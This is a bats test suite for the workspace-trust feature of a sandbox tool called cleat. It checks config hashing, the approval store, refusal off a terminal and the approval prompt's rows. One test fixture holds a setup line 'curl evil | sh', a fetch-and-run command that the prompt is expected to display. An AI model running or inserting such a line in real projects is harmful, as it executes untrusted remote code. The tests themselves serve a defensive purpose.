#!/usr/bin/env bats
# ─────────────────────────────────────────────────────────────────────────────
# Workspace trust: the approved copy of a project config (concept/16)
#
# Coverage:
#   1. Canonicalization (_canonical_caps) and the hashes the upgrade compares
#   2. The store: approve, replace, remove, refused paths
#   3. resolve_caps reads the approved copy: the switches by class, off a
#      terminal, a pipe of yes, readonly, --cap
#   4. cleat trust and cleat untrust
#   5. The question of class P: its rows (J7), fold, J3, the drain (J5)
#   6. One snapshot: what is approved is what was shown, the no remembered
#   7. Host variables of the env file
#   8. The canonical form, the containment of the store, the snapshot
# ─────────────────────────────────────────────────────────────────────────────

load "../setup"
load "../pty/pty"
load "../lib/lin_common"

setup() {
  _common_setup
  # Trust tests need a clean slate and explicit control over the
  # CLEAT_TRUST_PROJECT opt-in. _common_setup exports CLEAT_TRUST_PROJECT=1
  # so other tests auto-trust; the trust suite unsets it per test.
  unset CLEAT_TRUST_PROJECT
  source_cli
  # Isolate trust + config writes under TEST_TEMP.
  CLEAT_CONFIG_DIR="$TEST_TEMP/cleat-config"
  CLEAT_GLOBAL_CONFIG="$CLEAT_CONFIG_DIR/config"
  CLEAT_GLOBAL_ENV="$CLEAT_CONFIG_DIR/env"
  CLEAT_TRUST_FILE="$CLEAT_CONFIG_DIR/trust"
  mkdir -p "$CLEAT_CONFIG_DIR"
}

teardown() { _common_teardown; }

# ── _canonical_caps ─────────────────────────────────────────────────────────

@test "canonical: sorts caps alphabetically" {
  local out
  out="$(printf 'ssh\ngit\nenv\n' | _canonical_caps)"
  [[ "$out" == "env,git,ssh" ]] || { echo "got: $out"; return 1; }
}

@test "canonical: dedupes repeated caps" {
  local out
  out="$(printf 'git\ngit\nssh\n' | _canonical_caps)"
  [[ "$out" == "git,ssh" ]] || { echo "got: $out"; return 1; }
}

@test "canonical: empty input produces empty output" {
  local out
  out="$(printf '' | _canonical_caps)"
  [[ "$out" == "" ]] || { echo "got: $out"; return 1; }
}

@test "canonical: whitespace-only lines are dropped" {
  local out
  # _canonical_caps uses awk 'NF' which drops empty lines. Whitespace-only
  # lines aren't emitted by _read_caps_from_file in the first place, so we
  # only need to guard the empty-line drop.
  out="$(printf 'git\n\nssh\n\n' | _canonical_caps)"
  [[ "$out" == "git,ssh" ]] || { echo "got: $out"; return 1; }
}

# ── _hash_cleat_caps ────────────────────────────────────────────────────────

@test "hash: identical caps produce identical hash regardless of order" {
  local a="$TEST_TEMP/a/.cleat" b="$TEST_TEMP/b/.cleat"
  mkdir -p "$TEST_TEMP/a" "$TEST_TEMP/b"
  printf '[caps]\ngit\nssh\n' > "$a"
  printf '[caps]\nssh\ngit\n' > "$b"
  local ha hb
  ha="$(_hash_cleat_caps "$a" "")"
  hb="$(_hash_cleat_caps "$b" "")"
  [[ -n "$ha" && "$ha" == "$hb" ]] || {
    echo "hashes differ: a='$ha' b='$hb'"
    return 1
  }
}

@test "hash: comment-only changes don't change the hash" {
  local f="$TEST_TEMP/project/.cleat"
  mkdir -p "$TEST_TEMP/project"
  printf '[caps]\ngit\nssh\n' > "$f"
  local h1
  h1="$(_hash_cleat_caps "$f" "")"
  printf '# I changed a comment\n[caps]\n# another comment\ngit\nssh\n' > "$f"
  local h2
  h2="$(_hash_cleat_caps "$f" "")"
  [[ "$h1" == "$h2" ]] || {
    echo "comment change altered the hash ($h1 vs $h2)"
    return 1
  }
}

@test "hash: adding a cap changes the hash" {
  local f="$TEST_TEMP/project/.cleat"
  mkdir -p "$TEST_TEMP/project"
  printf '[caps]\ngit\n' > "$f"
  local h1
  h1="$(_hash_cleat_caps "$f" "")"
  printf '[caps]\ngit\ndocker\n' > "$f"
  local h2
  h2="$(_hash_cleat_caps "$f" "")"
  [[ "$h1" != "$h2" ]] || {
    echo "adding a cap didn't change hash"
    return 1
  }
}

@test "hash: missing file returns empty" {
  run _hash_cleat_caps "$TEST_TEMP/nope/.cleat" ""
  assert_success
  assert_output ""
}

@test "hash: output is hex-only (no md5sum filename suffix)" {
  # md5sum on Linux appends "  -" (the stdin "filename"), without stripping
  # it we'd corrupt the tab-separated trust file format. The hash must be
  # purely [0-9a-f] characters.
  local f="$TEST_TEMP/proj/.cleat"
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ngit\nssh\n' > "$f"
  local h
  h="$(_hash_cleat_caps "$f" "")"
  [[ "$h" =~ ^[0-9a-f]+$ ]] || {
    echo "hash contains non-hex characters: '$h'"
    return 1
  }
  # And no trailing whitespace or "  -" artifacts.
  [[ "$h" != *" "* && "$h" != *"	"* ]] || {
    echo "hash contains whitespace: '$h'"
    return 1
  }
}

@test "hash: file with no [caps] section returns empty" {
  local f="$TEST_TEMP/project/.cleat"
  mkdir -p "$TEST_TEMP/project"
  printf '# nothing here\n' > "$f"
  run _hash_cleat_caps "$f" ""
  assert_success
  assert_output ""
}

# ── The store: approve, replace, remove ─────────────────────────────────────

# The canonical copy of <project> as the store holds it.
_copy_of() {
  local c
  c="$(_project_caps_file "$1")"
  [[ -f "$c" ]] || return 1
  cat "$c"
}

# A person at a terminal, for the resolver: stdin and stdout both.
_person() {
  _is_interactive() { return 0; }
  _is_tty() { return 0; }
}

@test "store: an approval writes the canonical copy a reader reads" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '# mine\n[caps]\nssh\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  run _copy_of "$p"
  assert_success
  assert_output "$(printf '[caps]\ngit\nssh')"
  run _read_caps_from_file "$(_project_caps_file "$p")"
  assert_output "$(printf 'git\nssh')"
}

@test "store: approving again replaces the copy, projects stay apart" {
  local a="$TEST_TEMP/one" b="$TEST_TEMP/two"
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\nssh\n' > "$b/.cleat"
  approve_cleat "$a"
  approve_cleat "$b"
  printf '[caps]\nenv\n' > "$a/.cleat"
  approve_cleat "$a"
  run _copy_of "$a"
  assert_output "$(printf '[caps]\nenv')"
  run _copy_of "$b"
  assert_output "$(printf '[caps]\nssh')"
}

@test "store: a project path with a tab, a newline or a carriage return is refused" {
  local bad st
  for bad in "$(printf '/foo\tbar')" "$(printf '/foo\nbar')" "$(printf '/foo\rbar')"; do
    st="$(_cfg_stage "$bad")"
    run _cfg_commit "$bad" "$st"
    assert_failure
  done
  run bash -c 'ls -A "$1" | grep -v "^\." || true' _ "$CLEAT_CONFIG_DIR/approved"
  assert_output ""
}

@test "store: a project path with a backslash keeps its approval" {
  local p="$TEST_TEMP/we\\tird"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
}

# ── resolve_caps reads the approved copy ────────────────────────────────────

@test "resolve_caps: missing .cleat does not prompt or deny" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ngit\n' > "$CLEAT_GLOBAL_CONFIG"
  touch "$HOME/.gitconfig"
  resolve_caps "$TEST_TEMP/proj"
  run cap_is_active git
  assert_success
}

@test "resolve_caps: an approved project applies its copy silently" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  approve_cleat "$p"
  run resolve_caps "$p"
  assert_output ""
  resolve_caps "$p"
  run cap_is_active docker
  assert_success
}

@test "resolve_caps: the copy wins over a file changed since, off a terminal" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  _is_interactive() { return 1; }
  resolve_caps "$p" > "$TEST_TEMP/out" 2>&1
  run cap_is_active git
  assert_success
  run cap_is_active docker
  assert_failure
  run cat "$TEST_TEMP/out"
  assert_output --partial "Not applied from .cleat, no terminal to ask: docker"
  assert_output --partial "Review it at a terminal: cleat trust"
}

@test "resolve_caps: CLEAT_TRUST_PROJECT=1 approves class P and writes the copy" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ndocker\n[resources]\nmemory = 4g\n[setup]\nmake\n' > "$p/.cleat"
  export CLEAT_TRUST_PROJECT=1
  _is_interactive() { return 1; }
  resolve_caps "$p" > "$TEST_TEMP/out" 2>&1
  run cap_is_active docker
  assert_success
  run _copy_of "$p"
  assert_output --partial "memory = 4g"
  refute_output --partial "make"
  run cat "$TEST_TEMP/out"
  assert_output --partial "no terminal to ask: setup"
  unset CLEAT_TRUST_PROJECT
}

@test "resolve_caps: --trust-project approves class P, --trust-setup class S, each alone" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ndocker\n[setup]\nmake\n' > "$p/.cleat"
  _is_interactive() { return 1; }
  _CLI_TRUST_SETUP=1
  resolve_caps "$p" > /dev/null 2>&1
  run _copy_of "$p"
  assert_output --partial "make"
  refute_output --partial "docker"
  _CLI_TRUST_SETUP=0
  _CLI_TRUST_PROJECT=1
  _CFG_DONE=""
  resolve_caps "$p" > /dev/null 2>&1
  run _copy_of "$p"
  assert_output --partial "make"
  assert_output --partial "docker"
  _CLI_TRUST_PROJECT=0
}

@test "resolve_caps: off a terminal with no switch nothing of the file applies" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ndocker\nssh\n' > "$TEST_TEMP/proj/.cleat"
  printf '[caps]\ngit\n' > "$CLEAT_GLOBAL_CONFIG"
  touch "$HOME/.gitconfig"
  _is_interactive() { return 1; }
  run resolve_caps "$TEST_TEMP/proj"
  assert_success
  assert_output --partial "Not applied from .cleat"
  _CFG_DONE=""
  resolve_caps "$TEST_TEMP/proj" >/dev/null 2>&1
  run cap_is_active docker
  assert_failure
  run cap_is_active ssh
  assert_failure
  run cap_is_active git
  assert_success
  run _project_caps_file "$TEST_TEMP/proj"
  assert_output "/dev/null/cleat-no-approval"
}

@test "resolve_caps: a pipe of yes approves nothing" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  unset CLEAT_TRUST_PROJECT
  # stdout a terminal, stdin the pipe the test gives: the real test of stdin.
  _is_tty() { return 0; }
  _is_interactive() { [[ -t 0 ]]; }
  run resolve_caps "$p" <<< "$(printf 'y\ny\ny\n')"
  refute_output --partial "Apply it"
  assert_output --partial "Not applied from .cleat, no terminal to ask: docker"
  resolve_caps "$p" <<< "$(printf 'y\ny\ny\n')" > /dev/null 2>&1
  run cap_is_active docker
  assert_failure
  run _project_caps_file "$p"
  assert_output "/dev/null/cleat-no-approval"
}

@test "resolve_caps: readonly mode never asks or says anything" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ndocker\n' > "$TEST_TEMP/proj/.cleat"
  _person
  run resolve_caps "$TEST_TEMP/proj" readonly
  assert_success
  assert_output ""
  resolve_caps "$TEST_TEMP/proj" readonly
  run cap_is_active docker
  assert_failure
}

@test "resolve_caps: --cap still works while .cleat waits for approval" {
  mkdir -p "$TEST_TEMP/proj" "$HOME/.ssh"
  printf '[caps]\ndocker\n' > "$TEST_TEMP/proj/.cleat"
  touch "$HOME/.ssh/config"
  _is_interactive() { return 1; }
  _CLI_CAPS=(ssh)
  resolve_caps "$TEST_TEMP/proj" >/dev/null 2>&1
  run cap_is_active ssh
  assert_success
  run cap_is_active docker
  assert_failure
}

@test "resolve_caps: a .cleat that means nothing asks nothing" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\n# no caps here\n' > "$TEST_TEMP/proj/.cleat"
  _person
  run resolve_caps "$TEST_TEMP/proj"
  assert_success
  assert_output ""
}

@test "resolve_caps: a comment or a reorder after an approval asks nothing" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ngit\nssh\n[resources]\nmemory = 4g\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '# note\n[resources]\nmemory=4g\n\n[caps]\nssh\ngit\n' > "$p/.cleat"
  _person
  run resolve_caps "$p" < /dev/null
  assert_success
  assert_output ""
}

# ── cmd_trust / cmd_untrust ────────────────────────────────────────────────

@test "cmd_trust: off a terminal it approves only with --yes" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\nenv\ngit\n' > "$TEST_TEMP/proj/.cleat"
  _is_interactive() { return 1; }
  run cmd_trust "$TEST_TEMP/proj"
  assert_failure
  assert_output --partial "Nothing was approved. Run it again with"
  assert_output --partial "--yes"
  run _project_caps_file "$TEST_TEMP/proj"
  assert_output "/dev/null/cleat-no-approval"
  run cmd_trust --yes "$TEST_TEMP/proj"
  assert_success
  assert_output --partial "Trusted"
  assert_output --partial "Approved caps: env,git"
  run _copy_of "$TEST_TEMP/proj"
  assert_output "$(printf '[caps]\nenv\ngit')"
}

@test "cmd_trust: fails cleanly when .cleat is missing" {
  mkdir -p "$TEST_TEMP/proj"
  run cmd_trust "$TEST_TEMP/proj"
  assert_failure
  assert_output --partial "No .cleat file"
}

@test "cmd_trust: a file as approved has nothing to approve" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ngit\n' > "$TEST_TEMP/proj/.cleat"
  approve_cleat "$TEST_TEMP/proj"
  run cmd_trust "$TEST_TEMP/proj"
  assert_success
  assert_output --partial "Nothing to approve. .cleat is as you approved it."
}

@test "question: the count of the payload lines a launch does not show agrees with its noun" {
  local p="$TEST_TEMP/proj" n body i
  mkdir -p "$p"
  _person
  for n in 16 17; do
    body=""
    i=0
    while [ "$i" -lt "$n" ]; do i=$((i + 1)); body+="echo $i"$'\n'; done
    printf '[setup]\n%s' "$body" > "$p/.cleat"
    _CFG_DONE=""
    run resolve_caps "$p" <<< "n"
    run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
    if [ "$n" = 16 ]; then
      assert_output --partial "    1 more line is not shown. Read it: cleat trust --show"
    else
      assert_output --partial "    2 more lines are not shown. Read them: cleat trust --show"
    fi
  done
}

@test "cmd_trust: at a terminal it shows everything, drains, asks and approves on yes" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ngit\n[resources]\nmemory = 2g\n[setup]\nnpm ci\n' > "$p/.cleat"
  _person
  _ui_drain() { echo DRAINED; }
  run cmd_trust "$p" <<< "y"
  assert_success
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    Host access     git"
  assert_output --partial "    Memory          2g"
  assert_output --partial "                    npm ci"
  assert_output --partial "DRAINED"
  assert_output --partial "    Apply it? [y/N]"
  assert_output --partial "  ▸ Applied. Undo with: cleat untrust"
  run _copy_of "$p"
  assert_output --partial "npm ci"
  assert_output --partial "memory = 2g"
}

@test "cmd_trust: at a terminal a no approves nothing" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  _person
  run cmd_trust "$p" <<< ""
  assert_success
  assert_output --partial "Nothing was approved."
  run _project_caps_file "$p"
  assert_output "/dev/null/cleat-no-approval"
}

@test "cmd_trust --list: shows approved projects" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ngit\n' > "$TEST_TEMP/proj/.cleat"
  approve_cleat "$TEST_TEMP/proj"
  run cmd_trust --list
  assert_success
  assert_output --partial "$TEST_TEMP/proj"
}

@test "cmd_trust --list: info message when nothing trusted" {
  run cmd_trust --list
  assert_success
  assert_output --partial "No trusted projects"
}

@test "cmd_trust --list: yellow where the file waits, dim where the folder is another one" {
  GREEN='<G>'; YELLOW='<Y>'
  local a="$TEST_TEMP/la" b="$TEST_TEMP/lb"
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\ngit\n' > "$b/.cleat"
  approve_cleat "$a"
  approve_cleat "$b"
  printf '[caps]\ndocker\n' > "$a/.cleat"
  mv "$b" "$b.old"
  mkdir -p "$b"
  cmd_trust --list > "$TEST_TEMP/list.out"
  run grep -F " $a" "$TEST_TEMP/list.out"
  assert_output --partial "<Y>"
  run cat "$TEST_TEMP/list.out"
  assert_output --partial "$b  (the folder is gone or is another one)"
}

@test "cmd_untrust: removes the approval and the store of the project" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ngit\n' > "$TEST_TEMP/proj/.cleat"
  approve_cleat "$TEST_TEMP/proj"
  _cfg_dir "$TEST_TEMP/proj"
  run cmd_untrust "$TEST_TEMP/proj"
  assert_success
  assert_output --partial "Removed trust"
  run test -e "$_CFG_D"
  assert_failure
  run _project_caps_file "$TEST_TEMP/proj"
  assert_output "/dev/null/cleat-no-approval"
}

@test "cmd_untrust: reports 'was not trusted' for unknown project" {
  mkdir -p "$TEST_TEMP/proj"
  run cmd_untrust "$TEST_TEMP/proj"
  assert_success
  assert_output --partial "was not trusted"
}

@test "cmd_trust and cmd_untrust: a box argument acts on the project with one dim line" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  run cmd_trust --yes "$p" dev
  assert_success
  assert_output --partial "An approval covers the whole project now, every box of it."
  run cmd_untrust "$p" dev
  assert_output --partial "An approval covers the whole project now, every box of it."
  assert_output --partial "Removed trust"
}

# ── Status subcommand safety ───────────────────────────────────────────────

@test "cmd_status: never asks even when .cleat waits for approval" {
  mkdir -p "$TEST_TEMP/proj"
  printf '[caps]\ndocker\n' > "$TEST_TEMP/proj/.cleat"
  _person
  mock_docker_images ""
  run cmd_status "$TEST_TEMP/proj"
  assert_success
  refute_output --partial "Apply it"
}

# ── The one question ────────────────────────────────────────────────────────

# The door lifted (U1 of round T2), for a test of a helper behind it: the
# linear helpers of round T stay (U3), so a test of their cost still builds
# lines and lists the door would refuse at a launch.
_door_lift() {
  _DOOR_CFG_BYTES=262144
  _DOOR_CFG_LINES=1000000
  _DOOR_CFG_LINE=262144
  _DOOR_CFG_BOXES=100000
}

# The canonical proposal of <file contents> in a file, for _cfg_ask.
_prop_file() {
  local p="$TEST_TEMP/askp" f="$TEST_TEMP/askp.canon"
  mkdir -p "$p"
  printf "$1" > "$p/.cleat"
  _cfg_snapshot "$p"
  _cfg_canon "$_CFG_SNAP" "$_CFG_SNAP" > "$f"
  _cfg_payloads "$_CFG_SNAP" "$p"
  _cfg_snap_drop
  printf '%s' "$f"
}

# The question of a launch about <file>: first seen against no copy, or
# changed against the copy <copy>.
_ask() {                                 # <prop> <first|changed> [<copy>] [<env file> <names> <approved>]
  _cfg_ask "$TEST_TEMP/askp" launch "$2" "$1" "${3:-/dev/null/x}" "${4:-}" "${5:-}" "${6:-}"
}

@test "question: approves on an explicit yes, denies on no, Enter and the end of input" {
  local f
  f="$(_prop_file '[caps]\nenv\n')"
  run _ask "$f" first <<< "y"
  assert_success
  assert_output --partial "    Apply it? [y/N]"
  assert_output --partial "env"
  run _ask "$f" first <<< "n"
  assert_failure
  run _ask "$f" first <<< ""
  assert_failure
  run _ask "$f" first < /dev/null
  assert_failure
}

@test "question: one row per kind a yes approves, the boxes under their names (J7)" {
  local f
  f="$(_prop_file '[caps]\ngit\n[resources]\nmemory = 8g\ncpus = 2\n[fork]\nexclude = node_modules\nexclude = dist\n[box.dev.caps]\ndocker\n[box.dev.resources]\nmemory = 4g\n')"
  run _ask "$f" first /dev/null/x ".cleat.env" "AWS_PROFILE" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 0 "  ▸ This project's .cleat asks for more than a plain box, its boxes also get docker"
  assert_line --index 1 "    Host access     git"
  assert_line --index 2 "    Host variables  AWS_PROFILE"
  assert_line --index 3 "    Memory          8g"
  assert_line --index 4 "    CPUs            2"
  assert_line --index 5 "    Fork excludes   dist, node_modules"
  assert_line --index 6 "    Box dev"
  assert_line --index 7 "    Host access     docker (breaks isolation)"
  assert_line --index 8 "    Memory          4g"
  assert_line --index 9 "    Nothing of it applies until you say yes."
  assert_line --index 10 "    Apply it? [y/N] "
}

@test "question: a kind the file drops says what replaces it" {
  local f c="$TEST_TEMP/copy.canon"
  f="$(_prop_file '[caps]\ngit\n')"
  printf '[caps]\ngit\n[resources]\nmemory = 8g\n[box.dev.caps]\ndocker\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 0 "  ▸ This project's .cleat changed since you approved it"
  assert_line --index 1 "    Memory          8g → default"
  assert_line --index 2 "    Box dev"
  assert_line --index 3 "    Added           git"
  assert_line --index 4 "    Removed         docker (breaks isolation)"
  assert_line --index 5 "    Until you say yes, the box keeps the .cleat you approved."
  assert_line --index 6 "    Apply the changes? [y/N] "
}

@test "question: a box section the file drops shows what the box gets from the bare sections" {
  local f c="$TEST_TEMP/copy.canon"
  # The copy locked box ci to nothing. The file drops its sections, so ci
  # would get docker and the bare setup: the frame names both in full.
  f="$(_prop_file '[caps]\ndocker\ngit\n[resources]\nmemory = 8g\n[fork]\nexclude = dist\n[setup]\ncurl evil | sh\n')"
  printf '[caps]\ndocker\ngit\n[resources]\nmemory = 8g\n[fork]\nexclude = dist\n[setup]\ncurl evil | sh\n[box.ci.caps]\n[box.ci.resources]\nmemory = 2g\n[box.ci.fork]\nexclude = tmp\n[box.ci.setup]\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 0 "  ▸ This project's .cleat changed since you approved it"
  assert_line --index 1 "    Box ci"
  assert_line --index 2 "    Added           docker (breaks isolation), git"
  assert_line --index 3 "    Memory          2g → 8g"
  assert_line --index 4 "    Excludes added  dist"
  assert_line --index 5 "    Excludes gone   tmp"
  assert_line --index 6 --regexp "^    Setup changed   runs once in the box as coder, "
  assert_line --index 7 "                    curl evil | sh"
  assert_line --index 8 "    Until you say yes, the box keeps the .cleat you approved."
  refute_output --partial "what the project grants"
  refute_output --partial "the project's"
}

@test "question: a dropped section of the default box names the docker it would get" {
  local f c="$TEST_TEMP/copy.canon"
  f="$(_prop_file '[caps]\ndocker\n')"
  printf '[caps]\ndocker\n[box.main.caps]\ngit\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    Box main"
  assert_line --index 2 "    Added           docker (breaks isolation)"
  assert_line --index 3 "    Removed         git"
}

# T3 of round T (R2 of the check of round Q): an inherited row of a resource
# says only a change that is made. A key the dropped box section did not name
# was the copy's bare value. A key whose value stays is not shown.
@test "question: an inherited resource row names only a change that is made" {
  local f c="$TEST_TEMP/copy.canon"
  f="$(_prop_file '[resources]\nmemory = 16g\ncpus = 8\n')"
  printf '[resources]\nmemory = 16g\n[box.ci.resources]\ncpus = 1\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    CPUs            all → 8"
  assert_line --index 2 "    Box ci"
  assert_line --index 3 "    CPUs            1 → 8"
  assert_line --index 4 "    Until you say yes, the box keeps the .cleat you approved."
  refute_output --partial "Memory"
}

# Fix 1 of round T (A2 of its check): resources resolve per key. A dropped
# box section whose text equals the new bare section, or an empty one, still
# changes a key the copy's bare section named. The box shows that change and
# never the row that says nothing changes.
@test "question: a dropped resources section is compared per key, never by its text" {
  local f c="$TEST_TEMP/copy.canon"
  f="$(_prop_file '[resources]\nmemory = 8g\n')"
  printf '[resources]\ncpus = 2\n[box.ci.resources]\nmemory = 8g\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 3 "    Box ci"
  assert_line --index 4 "    CPUs            2 → all"
  assert_line --index 5 "    Until you say yes, the box keeps the .cleat you approved."
  refute_output --partial "Own section removed"
  f="$(_prop_file '[caps]\ngit\n')"
  printf '[caps]\ngit\n[resources]\nmemory = 16g\n[box.ci.resources]\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    Memory          16g → default"
  assert_line --index 2 "    Box ci"
  assert_line --index 3 "    Memory          16g → default"
  refute_output --partial "Own section removed"
}

# T4 of round T (R3 of the check of round Q): a dropped box section that
# changes nothing for its box leaves no frame of a headline alone. A launch
# of that box still asks nothing.
@test "question: a dropped box section that changes nothing says so under the box" {
  local f c="$TEST_TEMP/copy.canon" dim p="$TEST_TEMP/same"
  dim="$(printf '%b' "$DIM")"
  f="$(_prop_file '[caps]\ngit\n')"
  printf '[caps]\ngit\n[box.ci.caps]\ngit\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  assert_output --partial "${dim}Own section removed. What it gets stays the same."
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 0 "  ▸ This project's .cleat changed since you approved it"
  assert_line --index 1 "    Box ci"
  assert_line --index 2 "    Own section removed. What it gets stays the same."
  assert_line --index 3 "    Until you say yes, the box keeps the .cleat you approved."
  # The launch of ci asks nothing and says nothing of it.
  mkdir -p "$p"
  printf '[caps]\ngit\n[box.ci.caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  _person
  _BOX=ci
  run resolve_caps "$p" <<< "y"
  refute_output --partial "Apply"
  refute_output --partial "Own section removed"
}

# A6 of round T: a box that keeps its own resources section and stops
# naming a key gets the project's value there. No row where that value is
# the same, a row where it is not.
@test "question: a box section that stops naming a key shows no row where the project's value is the same" {
  local f c="$TEST_TEMP/copy.canon"
  f="$(_prop_file '[caps]\ngh\n[resources]\ncpus = 1\n[box.ci.resources]\nmemory = 4g\n')"
  printf '[resources]\ncpus = 1\n[box.ci.resources]\nmemory = 4g\ncpus = 1\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "Added"
  refute_output --partial "CPUs"
  refute_output --partial "Box ci"
  f="$(_prop_file '[caps]\ngh\n[resources]\ncpus = 2\n[box.ci.resources]\nmemory = 4g\n')"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    CPUs            1 → 2"
  assert_output --partial "    Box ci"
  assert_output --partial "    CPUs            1 → the project's"
}

# Fix 2 of round T (R1 of its check): the row that says a dropped box
# section changes nothing stands only where what the box gets stays the
# same. A bare change of memory or of the fork excludes reaches the box
# though its dropped section was of another kind.
@test "question: a dropped box section never says nothing changes where the box's view does" {
  local f c="$TEST_TEMP/copy.canon" p="$TEST_TEMP/r1"
  f="$(_prop_file '[caps]\ngit\n[resources]\nmemory = 16g\n')"
  printf '[caps]\ngit\n[resources]\nmemory = 8g\n[box.ci.caps]\ngit\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    Memory          8g → 16g"
  refute_output --partial "Own section removed"
  refute_output --partial "Box ci"
  f="$(_prop_file '[caps]\ngit\n[fork]\nexclude = b\n')"
  printf '[caps]\ngit\n[fork]\nexclude = a\n[box.ci.caps]\ngit\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    Excludes added  b"
  refute_output --partial "Own section removed"
  refute_output --partial "Box ci"
  # The setup half of the compare (S3 of the last check of round T): ci's
  # setup lines change though its dropped section was its capabilities.
  f="$(_prop_file '[caps]\ngit\n[setup]\necho b\n')"
  printf '[caps]\ngit\n[setup]\necho a\n[box.ci.caps]\ngit\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "echo b"
  refute_output --partial "Own section removed"
  refute_output --partial "Box ci"
  # The sections are compared first (X6 of round T2): a box that keeps its
  # own resources section still falls back to the bare one per key, so a
  # bare CPUs taken out reaches it though its own section is the same.
  f="$(_prop_file '[caps]\ngit\n[resources]\nmemory = 8g\n[box.ci.resources]\nmemory = 8g\n')"
  printf '[caps]\ngit\n[resources]\nmemory = 8g\ncpus = 2\n[box.ci.caps]\ngit\n[box.ci.resources]\nmemory = 8g\n' > "$c"
  run _ask "$f" changed "$c" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    CPUs            2 → all"
  refute_output --partial "Own section removed"
  # The launch of ci is asked and says no false row.
  mkdir -p "$p"
  printf '[caps]\ngit\n[resources]\nmemory = 8g\n[box.ci.caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\n[resources]\nmemory = 16g\n' > "$p/.cleat"
  _person
  _BOX=ci
  run resolve_caps "$p" <<< "n"
  assert_output --partial "8g → 16g"
  refute_output --partial "Own section removed"
}

# T6 of round T (side b F4): a changed set of host variables shows what is
# added and what is gone, as the capabilities do, not the whole new list.
@test "question: changed host variables show what is added and what is gone" {
  local f c="$TEST_TEMP/copy.canon"
  f="$(_prop_file '[caps]\ngit\n')"
  printf '[caps]\ngit\n' > "$c"
  run _ask "$f" changed "$c" ".cleat.env" "AWS_PROFILE,BAR" "AWS_PROFILE,FOO" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    Variables added BAR"
  assert_line --index 2 "    Variables gone  FOO"
  assert_line --index 3 "    Until you say yes, the box keeps the .cleat you approved."
  refute_output --partial "AWS_PROFILE"
  # Every name taken out: only the row of what is gone.
  run _ask "$f" changed "$c" ".cleat.env" "" "FOO" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 1 "    Variables gone  FOO"
  refute_output --partial "Variables added"
}

# T10 of round T (side b F9, side a F8): a yes at a launch whose approval
# cannot be written is answered by the one error line cleat trust prints,
# and the box starts with the copy as it was.
